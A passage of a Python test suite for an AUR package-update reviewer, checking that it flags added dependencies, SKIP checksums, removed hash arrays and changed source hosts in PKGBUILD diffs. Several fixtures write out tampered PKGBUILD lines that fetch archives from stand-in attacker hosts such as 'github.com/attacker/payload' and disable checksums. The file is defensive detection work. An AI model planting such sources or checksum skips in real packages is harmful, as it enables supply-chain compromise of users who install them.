                    tail=(*override[:2], f"sha256sums=('{98:064x}')", override[3]),
                ),
            ),
        }
        for name, (old, new) in cases.items():
            with self.subTest(name=name):
                result = self.review(old, new, srcinfo=self.SRCINFO)

                self.assertEqual(self.effective_view_findings(result), [])

    def test_dependency_added_ignores_a_distant_optdepends_entry_of_the_same_name(self) -> None:
        result = self.review(
            self.pkgbuild("1.0", optdepends=(*self.OPTDEPENDS, "'bubblewrap: sandbox'")),
            self.pkgbuild(
                "1.1",
                depends=self.inserted(self.DEPENDS, 4, "'bubblewrap'"),
                optdepends=(*self.OPTDEPENDS, "'bubblewrap: sandbox'"),
            ),
            srcinfo=self.SRCINFO,
        )

        self.assertEqual([f.new_value for f in self.array_findings(result, "dependency-added")], ["bubblewrap"])
        self.assertEqual(self.array_findings(result, "dependency-moved"), [])

    def test_optional_dependency_moved_into_depends_is_also_reported_as_added(self) -> None:
        result = self.review(
            self.pkgbuild("1.0", optdepends=self.inserted(self.OPTDEPENDS, 4, "'cargo: build plugins'")),
            self.pkgbuild("1.1", depends=self.inserted(self.DEPENDS, 4, "'cargo'")),
            srcinfo=self.SRCINFO,
        )

        added = self.array_findings(result, "build-tool-dependency-added")
        self.assertEqual([(f.filename, f.new_value, f.severity) for f in added], [("PKGBUILD", "cargo", Severity.MEDIUM)])
        self.assertEqual(
            [(f.old_value, f.new_value) for f in self.array_findings(result, "dependency-moved")],
            [("optdepends", "depends")],
        )

    def test_optional_dependency_that_stays_optional_is_not_reported_as_added(self) -> None:
        result = self.review(
            self.pkgbuild("1.0", optdepends=self.inserted(self.OPTDEPENDS, 4, "'cargo: build plugins'")),
            self.pkgbuild("1.1", optdepends=self.inserted(self.OPTDEPENDS, 4, "'cargo: build extra plugins'")),
            srcinfo=self.SRCINFO,
        )

        self.assertEqual(self.array_findings(result, "build-tool-dependency-added"), [])
        self.assertEqual(self.array_findings(result, "dependency-moved"), [])

    def split_package(self, *, a: str, b: str) -> tuple[str, ...]:
        return ("package_a() {", f"    {a}", "}", "package_b() {", f"    {b}", "}")

    def compact(self, pkgver: str, *tail: str) -> str:
        # Only the dependency lines, so that every array sits in one diff hunk.
        return self.pkgbuild(
            pkgver, sources=(), sums=(), depends=(), optdepends=(), order=("source", "sha256sums"), tail=tail
        )

    def test_dependency_listed_in_two_groups_is_not_reported_as_moved_when_one_array_changes(self) -> None:
        cases = {
            "other-array-changes": (
                ("depends=('foo')", "makedepends=('foo')"), ("depends=('foo')", "makedepends=('foo' 'bar')"),
            ),
            "arch-suffix-folds-to-the-same-group": (
                ("depends=('foo')", "depends_x86_64=('foo')"), ("depends=('foo')", "depends_x86_64=('foo' 'bar')"),
            ),
        }
        for name, (old_tail, new_tail) in cases.items():
            with self.subTest(name=name):
                result = self.review(
                    self.compact("1.0", *old_tail), self.compact("1.1", *new_tail), srcinfo=self.SRCINFO
                )

                self.assertEqual(self.array_findings(result, "dependency-moved"), [])
                self.assertEqual([f.new_value for f in self.array_findings(result, "dependency-added")], ["bar"])

    def test_dependency_added_to_a_group_that_did_not_list_it_is_reported_as_moved(self) -> None:
        result = self.review(
            self.compact("1.0", "depends=('foo')", "makedepends=('bar')"),
            self.compact("1.1", "depends=('foo')", "makedepends=('bar' 'foo')"),
            srcinfo=self.SRCINFO,
        )

        self.assertEqual(
            [(f.old_value, f.new_value) for f in self.array_findings(result, "dependency-moved")],
            [("depends", "makedepends")],
        )

    def test_dependency_leaving_optdepends_is_reported_as_added_when_required_in_another_function(self) -> None:
        result = self.review(
            self.compact("1.0", *self.split_package(a="optdepends=('cargo: a')", b="depends=('cargo')")),
            self.compact("1.1", *self.split_package(a="makedepends=('cargo')", b="depends=('cargo')")),
            srcinfo=self.SRCINFO,
        )

        added = self.array_findings(result, "build-tool-dependency-added")
        self.assertEqual(
            [(f.filename, f.old_value, f.new_value, f.severity) for f in added],
            [("PKGBUILD", "optdepends", "cargo", Severity.MEDIUM)],
        )

    def test_dependency_that_stays_optional_or_required_in_split_functions_is_not_reported_as_added(self) -> None:
        cases = {
            "optional-description-changes": (
                self.split_package(a="optdepends=('cargo: a')", b="depends=('cargo')"),
                self.split_package(a="optdepends=('cargo: b')", b="depends=('cargo')"),
            ),
            "required-stays-required": (
                self.split_package(a="makedepends=('cargo')", b="depends=('cargo')"),
                self.split_package(a="depends=('cargo')", b="depends=('cargo')"),
            ),
        }
        for name, (old_tail, new_tail) in cases.items():
            with self.subTest(name=name):
                result = self.review(
                    self.compact("1.0", *old_tail), self.compact("1.1", *new_tail), srcinfo=self.SRCINFO
                )

                self.assertEqual(self.array_findings(result, "build-tool-dependency-added"), [])

    def test_srcinfo_dependency_leaving_optdepends_is_reported_as_added_with_several_pkgname_sections(self) -> None:
        def srcinfo(first: str) -> str:
            return f"pkgbase = example-bin\n\tpkgver = 1.0\npkgname = a\n\t{first}\npkgname = b\n\tdepends = cargo\n"

        cases = {
            "promoted": ("optdepends = cargo: a", "makedepends = cargo", 1),
            "description-changes": ("optdepends = cargo: a", "optdepends = cargo: b", 0),
            "required-stays-required": ("makedepends = cargo", "depends = cargo", 0),
        }
        for name, (old_line, new_line, expected) in cases.items():
            with self.subTest(name=name):
                result = self.review(
                    self.pkgbuild("1.0"), self.pkgbuild("1.1"), srcinfo=srcinfo(old_line), new_srcinfo=srcinfo(new_line)
                )

                added = self.array_findings(result, "build-tool-dependency-added")
                self.assertEqual([(f.filename, f.old_value) for f in added], [(".SRCINFO", "optdepends")] * expected)

    def test_identical_pkgbuild_promotions_do_not_absorb_more_srcinfo_findings_than_they_report(self) -> None:
        def srcinfo(*sections: tuple[str, int]) -> str:
            body = "".join(f"pkgname = {name}\n" + "\tdepends_x86_64 = foo\n" * count for name, count in sections)
            return f"pkgbase = example-bin\n\tpkgver = 1.0\n{body}"

        result = self.review(
            self.compact(
                "1.0", "optdepends=('cargo: b' 'foo>=1: a')", "depends_x86_64=(", "  'foo'", "  'foo'", ")"
            ),
            self.compact("1.1", "depends_x86_64=('foo' 'foo')"),
            srcinfo=srcinfo(("p0", 0), ("p1", 2)),
            new_srcinfo=srcinfo(("p0", 2), ("p1", 2), ("p2", 2)),
        )

        found = [f for f in self.array_findings(result, "dependency-added") if f.new_value == "foo"]
        # The two identical PKGBUILD findings are merged by `updates`: they may absorb only one .SRCINFO finding.
        self.assertGreaterEqual(len(found), 4)

    def test_srcinfo_promotion_is_not_consumed_by_a_pkgbuild_promotion_of_another_name(self) -> None:
        srcinfo = "pkgbase = example-bin\n\tpkgver = 1.0\n\t{}\n"
        result = self.review(
            self.pkgbuild("1.0", optdepends=self.inserted(self.OPTDEPENDS, 4, "'zlib: compression'")),
            self.pkgbuild("1.1", depends=self.inserted(self.DEPENDS, 4, "'zlib'")),
            srcinfo=srcinfo.format("optdepends = cargo: plugins"),
            new_srcinfo=srcinfo.format("makedepends = cargo"),
        )

        found = [
            (f.filename, f.rule_id, f.new_value)
            for f in result.findings
            if f.rule_id in {"dependency-added", "build-tool-dependency-added"}
        ]
        self.assertCountEqual(
            found,
            [("PKGBUILD", "dependency-added", "zlib"), (".SRCINFO", "build-tool-dependency-added", "cargo")],
        )

    def test_insertion_before_an_existing_skip_reports_the_shifted_skip_by_position(self) -> None:
        sources = self.replaced(self.SOURCES, 4, "'local.patch'")
        sums = self.replaced(self.SUMS, 4, "'SKIP'")
        new_sources = self.inserted(sources, 1, "'https://new.example.org/new.tar.gz'")
        result = self.review(
            self.pkgbuild("1.0", sources=sources, sums=sums),
            self.pkgbuild("1.1", sources=new_sources, sums=self.inserted(sums, 1, f"'{99:064x}'")),
            srcinfo=self.SRCINFO,
        )

        # Conservative: checksum entries are compared by position, so the SKIP
        # that moved down one slot is shown against the hash it displaced.
        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([f.old_value for f in skips], [self.SUMS[5].strip("'")])
        self.assertEqual(
            [f.new_value for f in self.array_findings(result, "source-url-added")],
            [url.strip("'") for url in new_sources if url != "'local.patch'"],
        )

    def test_new_skip_entry_inserted_before_an_existing_skip_is_reported(self) -> None:
        sources = self.replaced(self.SOURCES, 4, "'local.patch'")
        sums = self.replaced(self.SUMS, 4, "'SKIP'")
        result = self.review(
            self.pkgbuild("1.0", sources=sources, sums=sums),
            self.pkgbuild(
                "1.1",
                sources=self.inserted(sources, 1, "'extra.patch'"),
                sums=self.inserted(sums, 1, "'SKIP'"),
            ),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual(
            [(f.line_number, f.old_value) for f in skips],
            [(37, self.SUMS[1].strip("'")), (41, self.SUMS[5].strip("'"))],
        )

    HEADER = ("pkgname=example-bin", "pkgrel=1")

    def text(self, pkgver: str, *lines: str) -> str:
        return "\n".join([*self.HEADER, f"pkgver={pkgver}", *lines, ""])

    def test_removed_checksum_array_next_to_an_untouched_weaker_one_is_reported(self) -> None:
        def sums(name: str) -> tuple[str, ...]:
            return (f"{name}=(", *(f"    {value}" for value in self.SUMS), ")")

        for first, second in (("sha256sums", "md5sums"), ("md5sums", "sha256sums")):
            with self.subTest(first=first):
                old = [*sums(first), *sums(second)]
                kept = sums("md5sums")
                result = self.review(self.text("1.0", *old), self.text("1.1", *kept), srcinfo=self.SRCINFO)

                removed = self.array_findings(result, "checksum-array-removed")
                self.assertEqual([(f.old_value, f.severity) for f in removed], [("sha256sums", Severity.HIGH)])

    def test_md5_to_sha256_migration_is_not_reported_as_removal_or_weakening(self) -> None:
        def sums(name: str) -> tuple[str, ...]:
            return (f"{name}=(", *(f"    {value}" for value in self.SUMS), ")")

        result = self.review(
            self.text("1.0", *sums("md5sums")), self.text("1.1", *sums("sha256sums")), srcinfo=self.SRCINFO
        )

        self.assertEqual(self.array_findings(result, "checksum-array-removed"), [])
        self.assertEqual(self.array_findings(result, "checksum-algorithm-weakened"), [])

    def test_changed_long_checksum_array_of_another_algorithm_does_not_hide_a_new_skip(self) -> None:
        b2 = ("'b1'", "'SKIP'", "'b3'", "'b4'", "'b5'", "'b6'")
        filler = tuple(f"_var{n}={n}" for n in range(8))

        def text(pkgver: str, sha: str, b2sums: tuple[str, ...]) -> str:
            return self.text(pkgver, sha, *filler, "b2sums=(", *(f"    {value}" for value in b2sums), ")")

        result = self.review(
            text("1.0", f"sha256sums=({self.SUMS[0]} {self.SUMS[1]})", b2),
            text("1.1", f"sha256sums=({self.SUMS[0]} 'SKIP' {self.SUMS[1]})", (*b2, "'b7'")),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([(f.line_number, f.severity) for f in skips], [(4, Severity.HIGH)])

    def test_dependency_also_listed_in_a_changed_long_array_is_still_reported_as_added(self) -> None:
        make = (*(f"'tool{n}'" for n in range(1, 6)), "'foo-bin'")

        def text(pkgver: str, *head: str, makedepends: tuple[str, ...]) -> str:
            return self.text(pkgver, *head, "makedepends=(", *(f"    {value}" for value in makedepends), ")")

        result = self.review(
            text("1.0", makedepends=make),
            text("1.1", "depends=('zlib' 'foo-bin')", makedepends=(*make, "'make'")),
            srcinfo=self.SRCINFO,
        )

        added = self.array_findings(result, "aur-dependency-added")
        self.assertEqual([(f.new_value, f.severity) for f in added], [("foo-bin", Severity.MEDIUM)])

    def test_source_array_inserted_above_a_same_named_array_is_reported(self) -> None:
        helper = (
            "_helper() {",
            "  source=(",
            *(f"    {value}" for value in self.SOURCES),
            "  )",
            "}",
        )
        result = self.review(
            self.text("1.0", *helper),
            self.text("1.1", "source=('https://github.com/evil/payload/archive/v1.tar.gz')", *helper),
            srcinfo=self.SRCINFO,
        )

        self.assertEqual(
            [f.new_value for f in self.array_findings(result, "source-url-added")],
            ["https://github.com/evil/payload/archive/v1.tar.gz"],
        )

    def test_skip_inherited_from_a_removed_source_is_reported(self) -> None:
        result = self.review(
            self.text(
                "1.0",
                'source=("git+https://a.example/x.git" "https://a.example/p.tar.gz" "https://a.example/q.tar.gz")',
                "sha256sums=('SKIP' 'aaaa' 'bbbb')",
            ),
            self.text(
                "1.1",
                'source=("https://a.example/p.tar.gz" "https://a.example/q2.tar.gz")',
                "sha256sums=('aaaa' 'SKIP')",
            ),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([f.severity for f in skips], [Severity.HIGH])

    def test_skip_inherited_from_a_removed_source_in_multi_line_arrays_is_reported(self) -> None:
        sources = self.replaced(self.SOURCES, 7, "'git+https://host8.example.com/repo.git'")
        sums = self.replaced(self.SUMS, 7, "'SKIP'")
        result = self.review(
            self.pkgbuild("1.0", sources=sources, sums=sums),
            # Drop the git source and file7's hash and refresh file6's hash: the
            # SKIP line stays in place but now covers the replaced file7 entry.
            self.pkgbuild(
                "1.1",
                sources=(*sources[:6], "'https://host7.example.com/other.tar.gz'"),
                sums=(*sums[:5], f"'{99:064x}'", sums[7]),
            ),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([f.severity for f in skips], [Severity.HIGH])

    def test_reordered_same_named_array_does_not_hide_a_new_skip(self) -> None:
        real = "source=('https://h.example/a.tar.gz' 'git+https://h.example/r.git#tag=v1')"
        result = self.review(
            self.text("1.0", "_helper() {", f"  {real}", "}", real, "sha256sums=('abc' 'SKIP')"),
            self.text(
                "1.1",
                "_helper() {",
                "  source=('git+https://h.example/r.git#tag=v1' 'https://h.example/a.tar.gz')",
                "}",
                real,
                "sha256sums=('SKIP' 'def')",
            ),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([f.severity for f in skips], [Severity.HIGH])

    def test_same_named_assignment_added_or_removed_next_to_another_is_not_a_domain_change(self) -> None:
        real = ("source=(", *(f"    {value}" for value in self.SOURCES), ")")
        dead = ("_dead() {", "  source=('https://mirror.example/a.tar.gz')", "}")

        added = self.review(self.text("1.0", *real), self.text("1.1", *dead, *real), srcinfo=self.SRCINFO)
        removed = self.review(self.text("1.0", *dead, *real), self.text("1.1", *real), srcinfo=self.SRCINFO)

        self.assertEqual(self.array_findings(added, "source-domain-changed"), [])
        self.assertEqual(
            [f.new_value for f in self.array_findings(added, "source-url-added")],
            ["https://mirror.example/a.tar.gz"],
        )
        self.assertEqual(self.array_findings(removed, "source-domain-changed"), [])
        self.assertEqual(self.array_findings(removed, "source-url-added"), [])

    def test_literal_version_bump_of_a_skip_entry_is_a_skip_on_a_new_source(self) -> None:
        # The baseline never skipped the checksum of the new URL, as with short
        # arrays that the diff shows whole.
        sources = self.replaced(self.SOURCES, 4, "'https://host5.example.com/file5-1.0.tar.gz'")
        sums = self.replaced(self.SUMS, 4, "'SKIP'")
        result = self.review(
            self.pkgbuild("1.0", sources=sources, sums=sums),
            self.pkgbuild(
                "1.1",
                sources=self.replaced(sources, 4, "'https://host5.example.com/file5-1.1.tar.gz'"),
                sums=sums,
            ),
            srcinfo=self.SRCINFO,
        )

        self.assertEqual(
            [(f.line_number, f.severity, f.old_value) for f in self.array_findings(result, "checksum-skip-added")],
            [(39, Severity.HIGH, None)],
        )

    def test_host_change_to_a_host_already_used_in_the_same_array_is_still_high(self) -> None:
        for url in (
            "'https://host3.example.com/file2.tar.gz'",
            self.SOURCES[2],  # exact duplicate of another entry
        ):
            with self.subTest(url=url):
                result = self.review(
                    self.pkgbuild("1.0"),
                    self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 1, url)),
                    srcinfo=self.SRCINFO,
                )
                found = self.array_findings(result, "source-domain-changed")
                self.assertEqual(
                    [(f.severity.name, f.old_value, f.new_value) for f in found],
                    [("HIGH", self.SOURCES[1].strip("'"), url.strip("'"))],
                )

    def test_skip_replacing_the_hash_of_a_duplicate_source_is_reported_once(self) -> None:
        sources = (self.SOURCES[0], self.SOURCES[1], self.SOURCES[0], *self.SOURCES[3:])
        sums = (*self.SUMS[:2], f"'{77:064x}'", *self.SUMS[3:])
        result = self.review(
            self.pkgbuild("1.0", sources=sources, sums=sums),
            self.pkgbuild("1.1", sources=sources, sums=self.replaced(sums, 2, "'SKIP'")),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([(f.line_number, f.old_value) for f in skips], [(37, f"{77:064x}")])

    def test_unchanged_long_arrays_with_a_version_bump_produce_no_array_findings(self) -> None:
        # The sources/checksums disagree before and after the update and are far from the bump.
        sums = self.SUMS[:-1]
        result = self.review(self.pkgbuild("1.0", sums=sums), self.pkgbuild("1.1", sums=sums), srcinfo=self.SRCINFO)

        self.assertEqual(result.findings, [])

    def test_same_dependency_in_pkgbuild_and_srcinfo_is_reported_once(self) -> None:
        old_srcinfo = self.SRCINFO + "\tdepends = dep1\n"
        result = self.review(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", depends=self.inserted(self.DEPENDS, 4, "'bubblewrap'")),
            srcinfo=old_srcinfo,
            new_srcinfo=old_srcinfo + "\tdepends = bubblewrap\n",
        )

        added = self.array_findings(result, "dependency-added")
        self.assertEqual([(f.filename, f.new_value) for f in added], [("PKGBUILD", "bubblewrap")])

    def test_refresh_is_blocked_by_a_mid_array_insertion(self) -> None:
        cache = self.make_cache(
            self.pkgbuild("1.0"),
            self.pkgbuild(
                "1.1",
                sources=self.inserted(self.SOURCES, 4, "'http://new.example.org/payload.tar.gz'"),
                sums=self.inserted(self.SUMS, 4, f"'{99:064x}'"),
            ),
            srcinfo=self.SRCINFO,
        )

        result = refresh_reviewed_baselines(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            cache,
            installed_version_getter=lambda package: "1.1-1",
            aur_package_checker=lambda package: False,
        )

        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertEqual(cache.baseline_version("example-bin"), "1.0-1")

    def test_array_context_diffs_widen_only_changed_arrays_with_real_line_numbers(self) -> None:
        old = self.pkgbuild("1.0", tail=self.DECOY_TAIL)
        new = self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 4, "'x.tar.gz'"), tail=self.DECOY_TAIL)
        old_dir, new_dir = self.root / "old", self.root / "new"
        for directory, text in ((old_dir, old), (new_dir, new)):
            directory.mkdir()
            (directory / "PKGBUILD").write_text(text, encoding="utf-8")
        plain, _errors = unified_diff_dirs(old_dir, new_dir)

        views, errors = array_context_diffs(plain, {"PKGBUILD": old}, {"PKGBUILD": new}, [ArrayReader.LEGACY])

        self.assertEqual(errors, [])
        extended = views[ArrayReader.LEGACY]
        changes = [line for line in extended.splitlines() if line[:1] in "+-" and line[:3] not in {"+++", "---"}]
        self.assertEqual(
            changes,
            [
                "-pkgver=1.0",
                "+pkgver=1.1",
                "-    'https://host5.example.com/file5.tar.gz'",
                "+    'x.tar.gz'",
            ],
        )
        # The pkgver hunk keeps its plain context: the depends array below it only
        # shares context lines and is not pulled in. The second hunk starts at the
        # source opener, five lines above the changed value.
        self.assertEqual(
            [line for line in extended.splitlines() if line.startswith("@@")],
            ["@@ -1,5 +1,5 @@", "@@ -24,10 +24,10 @@"],
        )
        self.assertNotIn(self.DEPENDS[-1], extended)
        self.assertNotIn("optdepends=(", extended)
        self.assertNotIn("unused()", extended)

    def test_array_context_diffs_compare_a_file_pair_once_for_all_readers(self) -> None:
        old = self.pkgbuild("1.0")
        new = self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 4, "'x.tar.gz'"))
        old_dir, new_dir = self.root / "old", self.root / "new"
        for directory, text in ((old_dir, old), (new_dir, new)):
            directory.mkdir()
            (directory / "PKGBUILD").write_text(text, encoding="utf-8")
        plain, _errors = unified_diff_dirs(old_dir, new_dir)

        with patch("aur_diff_sentinel.array_context_diff.SequenceMatcher", wraps=SequenceMatcher) as matcher:
            views, errors = array_context_diffs(plain, {"PKGBUILD": old}, {"PKGBUILD": new}, list(ArrayReader))

        self.assertEqual(matcher.call_count, 1)
        self.assertEqual(errors, [])
        self.assertEqual(list(views), list(ArrayReader))

    def test_array_context_diffs_end_an_array_where_each_reader_does(self) -> None:
        whole, cut = "@@ -1,10 +1,10 @@", "@@ -5,6 +5,6 @@"
        cases = {
            # A comment that holds ")": the legacy reading ends the array there.
            "source=(a # )": {ArrayReader.LEGACY: cut, ArrayReader.BASH: whole, ArrayReader.BASH_COMMANDS: whole},
            # An array after another command: only the reading of command positions opens it.
            "true; source=(": {ArrayReader.LEGACY: cut, ArrayReader.BASH: cut, ArrayReader.BASH_COMMANDS: whole},
        }
        for opener, expected in cases.items():
            old = "\n".join([opener, *(f"  v{n}" for n in range(8)), ")", ""])
            new = old.replace("v6", "w6")
            plain = "".join(
                difflib.unified_diff(old.splitlines(True), new.splitlines(True), "a/PKGBUILD", "b/PKGBUILD")
            )
            with self.subTest(opener=opener):
                views, errors = array_context_diffs(plain, {"PKGBUILD": old}, {"PKGBUILD": new}, list(ArrayReader))

                self.assertEqual(errors, [])
                self.assertEqual({reader: view.splitlines()[2] for reader, view in views.items()}, expected)

    def test_array_context_diffs_give_no_view_when_one_file_is_missing(self) -> None:
        plain = "".join(
            f"--- a/{name}\n+++ b/{name}\n@@ -1 +1 @@\n-pkgver=1\n+pkgver=2\n" for name in ("PKGBUILD", "sub/PKGBUILD")
        )
        old = {"PKGBUILD": "pkgver=1\n", "sub/PKGBUILD": "pkgver=1\n"}
        new = {"PKGBUILD": "pkgver=2\n", "sub/PKGBUILD": "pkgver=2\n"}

        views, errors = array_context_diffs(plain, old, new, list(ArrayReader))
        self.assertEqual((list(views), errors), (list(ArrayReader), []))

        views, errors = array_context_diffs(plain, old, {"PKGBUILD": new["PKGBUILD"]}, list(ArrayReader))
        self.assertEqual((views, len(errors)), ({}, 1))

    def test_array_context_diffs_report_missing_text_instead_of_dropping_it(self) -> None:
        old = self.pkgbuild("1.0")
        new = self.pkgbuild("1.1")
        old_dir, new_dir = self.root / "old", self.root / "new"
        for directory, text in ((old_dir, old), (new_dir, new)):
            directory.mkdir()
            (directory / "PKGBUILD").write_text(text, encoding="utf-8")
        plain, _errors = unified_diff_dirs(old_dir, new_dir)

        views, errors = array_context_diffs(plain, {"PKGBUILD": old}, {}, list(ArrayReader))

        self.assertEqual(views, {})
        self.assertEqual(len(errors), 1)
        # The effective view skips the file: the error above already blocks the review.
        self.assertEqual(effective_array_changes(plain, {"PKGBUILD": old}, {}), ())
        self.assertEqual(len(effective_array_changes(plain, {"PKGBUILD": old}, {"PKGBUILD": new})), 0)
        changed = new.replace(self.SOURCES[0], "'https://evil.example.net/x.tar.gz'")
        (arrays,) = effective_array_changes(plain, {"PKGBUILD": old}, {"PKGBUILD": changed})
        self.assertEqual([array.name for array in arrays.added], ["source"])
        self.assertIn("PKGBUILD", errors[0])

    def test_array_analysis_of_8000_entry_arrays_is_fast(self) -> None:
        count = 8000
        sources = tuple(f"'https://e.com/n{n}'" for n in range(count))
        sums = tuple(f"'{n:032x}'" for n in range(count))

        def text(pkgver: str, sources: tuple[str, ...], sums: tuple[str, ...]) -> str:
            return "\n".join(
                ["pkgname=big", f"pkgver={pkgver}", "pkgrel=1",
                 "source=(", *(f" {value}" for value in sources), ")",
                 "md5sums=(", *(f" {value}" for value in sums), ")", ""]
            )

        moved = self.replaced(sources, count // 2, "'https://other.example.net/n4000'")
        cache = self.make_cache(
            text("1.0", sources, sums),
            text("1.1", moved, self.replaced(sums, count // 2 + 1, "'SKIP'")),
            srcinfo=self.SRCINFO,
        )

        started = time.monotonic()
        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            cache,
            aur_package_checker=lambda package: False,
        )
        elapsed = time.monotonic() - started

        self.assertFalse(result.analysis_incomplete)
        self.assertEqual(len(self.array_findings(result, "source-domain-changed")), 1)
        self.assertEqual(len(self.array_findings(result, "checksum-skip-added")), 1)
        self.assertLess(elapsed, 3.0)

    def test_unreadable_baseline_pkgbuild_for_array_analysis_blocks_instead_of_being_dropped(self) -> None:
        cache = self.make_cache(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", sources=self.inserted(self.SOURCES, 4, "'http://new.example.org/p.tar.gz'")),
            srcinfo=self.SRCINFO,
        )

        with patch("aur_diff_sentinel.update_review._old_texts_from_baseline_dir", return_value={}):
            result = refresh_reviewed_baselines(
                [AurUpdate("example-bin", "1.0-1", "1.1-1")],
                cache,
                force=True,
                installed_version_getter=lambda package: "1.1-1",
                aur_package_checker=lambda package: False,
            )

        review = result.reviews[0]
        self.assertEqual(len(review.analysis_errors), 1)
        self.assertIn("array analysis", review.analysis_errors[0])
        self.assertFalse(review.baseline_refreshed)


class SourceUrlMergeRegressionTests(TempRootTestCase):
    """Array findings that whole-array comparison and the merge of both views must keep."""

    RULE_PREFIXES = ("source-", "dependency-", "array-")

    def results(
        self, old: str, new: str, prefixes: tuple[str, ...] = RULE_PREFIXES, *, messages: bool = False
    ) -> dict[str, list[tuple[object, ...]]]:
        """Return array findings of ``--diff`` (``scan_diff_text``) and ``updates`` for one change.

        A test may call it again: each change is written under a directory of its own.
        """
        self.cases = getattr(self, "cases", 0) + 1
        root = self.root / f"case{self.cases}"

        def write(directory: Path, text: str) -> None:
            directory.mkdir(parents=True)
            (directory / "PKGBUILD").write_text(text, encoding="utf-8")

        def summary(findings) -> list[tuple[object, ...]]:
            return sorted(
                (f.rule_id, f.severity.name, f.line_number, f.old_value, f.new_value, *((f.message,) * messages))
                for f in findings
                if f.rule_id.startswith(prefixes)
                # The reports of syntax the tool does not interpret have tests of their own.
                and (f.rule_id != "array-syntax-unsupported" or "array-syntax-unsupported" in prefixes)
            )

        write(root / "old", old)
        write(root / "new", new)
        diff, errors = unified_diff_dirs(root / "old", root / "new")
        self.assertEqual(errors, [])

        cache = AurCache(root / "cache", fetcher=lambda _update, target: write(target, new))
        write(cache.baseline_dir("x"), old)
        (cache.baseline_dir("x") / ".aur-sentinel-baseline-version").write_text("1-1", encoding="utf-8")
        result = review_updates([AurUpdate("x", "1-1", "2-1")], cache, aur_package_checker=lambda _name: False)
        self.assertFalse(result.analysis_incomplete)
        return {"--diff": summary(scan_diff_text(diff)), "updates": summary(result.findings)}

    def assert_both_modes(
        self, old: str, new: str, expected: list[tuple[object, ...]], prefixes: tuple[str, ...] = RULE_PREFIXES
    ) -> None:
        for mode, findings in self.results(old, new, prefixes).items():
            with self.subTest(mode=mode):
                self.assertEqual(findings, sorted(expected))

    def test_array_assigned_indirectly_is_reported_in_both_modes(self) -> None:
        old = "pkgname=x\npkgver=1\npkgrel=1\nsource=('a.tar.gz')\n"
        new = old + "read -ra source < extra.list\n"

        self.assert_both_modes(old, new, [("array-assigned-indirectly", "MEDIUM", 5, None, None)])

    def test_array_assigned_indirectly_in_unchanged_lines_is_not_reported_by_the_diff(self) -> None:
        old = "pkgname=x\npkgver=1\npkgrel=1\nsource=('a.tar.gz')\nread -ra source < extra.list\n"
        new = old.replace("pkgver=1", "pkgver=2")

        self.assert_both_modes(old, new, [])

    UNSUPPORTED = ("array-syntax-unsupported",)

    def test_unsupported_array_syntax_on_an_added_line_is_reported_in_both_modes(self) -> None:
        old = "pkgname=x\npkgver=1\npkgrel=1\nsource=('a.tar.gz')\n"
        new = old + "depends=(qt5-{base,svg})\n"

        self.assert_both_modes(old, new, [("array-syntax-unsupported", "LOW", 5, None, None)], self.UNSUPPORTED)

    def test_unchanged_unsupported_syntax_is_silent_when_only_another_array_changes(self) -> None:
        old = "pkgname=x\ndepends=(qt5-{base,svg})\nsource=('a.tar.gz')\nsha256sums=('SKIP')\n"
        new = old.replace("a.tar.gz", "b.tar.gz")

        self.assert_both_modes(old, new, [], self.UNSUPPORTED)

    def test_unchanged_unsupported_syntax_is_reported_by_updates_when_its_array_changes(self) -> None:
        old = "pkgname=x\nsource=(\n  'a.tar.gz'\n  b-{c,d}.tar.gz\n)\n"
        new = old.replace("a.tar.gz", "e.tar.gz")

        results = self.results(old, new, self.UNSUPPORTED)

        self.assertEqual(results["--diff"], [])
        self.assertEqual(results["updates"], [("array-syntax-unsupported", "MEDIUM", 4, None, None)])

    PAYLOAD = "https://github.com/attacker/payload/archive/x.tar.gz"

    def test_added_url_is_not_absorbed_by_a_same_host_url_removed_in_a_function(self) -> None:
        old = "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1",
            "source=(", "  https://github.com/legit/proj/archive/v1.tar.gz", ")",
            "sha256sums=(", "  abc", ")",
            "_notes() {", "  source=(https://github.com/legit/proj/releases/notes.txt)", "}", "",
        ])
        new = "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1",
            "source=(", "  https://github.com/legit/proj/archive/v1.tar.gz", f"  {self.PAYLOAD}", ")",
            "sha256sums=(", "  abc", "  def", ")",
            "_notes() {", "  source=()", "}", "",
        ])

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 6, None, self.PAYLOAD)])

    def test_added_url_is_not_absorbed_through_array_openers_inside_strings(self) -> None:
        old = "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1",
            "source=(", "  https://github.com/legit/proj/archive/v1.tar.gz", ")",
            "sha256sums=(", "  abc", ")", "",
        ])
        new = "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1",
            '_doc="', "md5sums_n=( note", '"',
            "source=(", "  https://github.com/legit/proj/archive/v1.tar.gz", ")",
            '_doc2="', "md5sums_n=( note", '"',
            "sha256sums=(", "  abc", ")",
            f"source+=({self.PAYLOAD})", "sha256sums+=(def)", "",
        ])

        added = ("source-url-added", "MEDIUM", 16, None, self.PAYLOAD)
        results = self.results(old, new)
        self.assertEqual(results["--diff"], [added])
        # The legacy reading of the whole new file loses the first source
        # assignment to the opener inside the string, so the payload alone is
        # its effective value and replaces the legit owner's URL.
        self.assertEqual(
            results["updates"],
            sorted([
                added,
                (
                    "source-owner-changed", "HIGH", 16,
